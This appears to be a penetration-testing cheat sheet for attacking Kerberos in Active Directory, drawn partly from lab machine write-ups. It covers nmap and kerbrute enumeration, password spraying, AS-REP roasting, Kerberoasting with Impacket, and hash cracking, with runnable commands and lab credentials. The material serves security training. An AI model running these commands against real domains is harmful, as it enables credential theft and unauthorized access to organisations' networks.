#### Kerberoasting

Now that I have valid domain creds, I tried to Kerberoast, but no tickets came back:

```
root@kali# GetUserSPNs.py -request -dc-ip 10.10.10.192 'blackfield.local/support:#00^BlackKnight'
Impacket v0.9.22.dev1+20200422.223359.23bbfbe1 - Copyright 2020 SecureAuth Corporation

No entries found!
```

**1. Identify Kerberos Service (Port 88)** **Nmap Scan for Kerberos and Related Services** 

```bash
nmap -p 88,464,53,389,636,3268,3269 -sV -sC -Pn -n --open <TARGET_IP>
```
 
- **Port 88 (TCP/UDP)**  - Kerberos Authentication
 
- **Port 464 (TCP/UDP)**  - Kerberos Password Reset (kadmin)
 
- **Port 53 (TCP/UDP)**  - DNS (useful for locating domain controllers)
 
- **Port 389 (TCP)**  - LDAP (used for querying Active Directory)
 
- **Port 636 (TCP)**  - LDAP over SSL
 
- **Port 3268 (TCP)**  - Global Catalog Service (used for AD)
 
- **Port 3269 (TCP)**  - Global Catalog Service over SSL
If Kerberos (port **88** ) is detected, the target is likely an **Active Directory Domain Controller** .

---

**2. Verify Kerberos with Service Queries** Once you've identified an open **port 88** , confirm the presence of a Kerberos service using:

```bash
nmap -p 88 --script=krb5-enum-users --script-args=krb5-enum-users.realm=<DOMAIN> <TARGET_IP>
```

This script attempts to enumerate valid Kerberos users.


---

**3. Check for Domain Name** If Kerberos is running, it is typically tied to a **Windows Active Directory domain** . You need to identify the domain name.**Using Reverse DNS Lookup** 

```bash
nslookup <TARGET_IP>
```

or


```bash
host <TARGET_IP>
```
**Using SMB Enumeration (if SMB is open)** 

```bash
nmblookup -A <TARGET_IP>
```

or


```bash
smbclient -L //<TARGET_IP> -N
```
If you get a **Domain Name** , it helps in future attacks like Kerberoasting.

---

**4. Enumerate Kerberos Tickets & Users** Once a domain is identified, use **kerbrute**  to brute-force usernames.**Using Kerbrute (User Enumeration)** 

```bash
./kerbrute_linux_amd64 userenum --dc <TARGET_IP> -d <DOMAIN> userlist.txt
```

or


```bash
kerbrute userenum -d <DOMAIN> --dc <TARGET_IP> userlist.txt
```

- If a response shows a valid username, Kerberos is likely running properly.
 
- **Valid usernames can later be used for password spraying.**

From windows
```
.\kerbrute_windows_amd64.exe passwordspray -d corp.com .\usernames.txt "Nexus123!"
```
---
w
**5. Check for Anonymous LDAP Access** 
LDAP (port 389) can sometimes allow unauthenticated queries.
**Using ldapsearch** 

```bash
ldapsearch -x -H ldap://<TARGET_IP> -b "DC=<DOMAIN>,DC=com"
```
If successful, it can reveal **usernames, groups, and computers** .

---

**6. Kerberos Pre-authentication Enumeration** Kerberos pre-authentication may be disabled for some accounts, allowing **AS-REP Roasting** .**Using Impacket’s GetNPUsers** 

```bash
impacket-GetNPUsers corp.com/ -usersfile usernames.txt -dc-ip 192.168.162.70 -no-pass -request -format hashcat -outputfile asreproast.txt
```
 
- If you get a **hash** , you can crack it using:

```bash
john --wordlist=rockyou.txt hashfile
```
or

```bash
hashcat -m 18200 hashfile /usr/share/wordlists/rockyou.txt
```


---

**7. Checking for Kerberoastable Accounts** If you find valid usernames, check if they have **SPN (Service Principal Names)**  associated.**Using Impacket’s GetUserSPNs** 

```bash
GetUserSPNs.py -request -dc-ip 10.10.10.100 'active.htb/SVC_TGS:GPPstillStandingStrong2k18'
```
If successful, it will return **Kerberos Ticket hashes (TGS-REP)** , which can be cracked offline.

---

**Conclusion** 
By following these steps, you systematically enumerate Kerberos and identify potential attack vectors like:
 
- **AS-REP Roasting**
 
- **Kerberoasting**
 
- **Password Spraying**
 
- **Brute Force User Enumeration**
 
- **LDAP Querying for Domain Info**

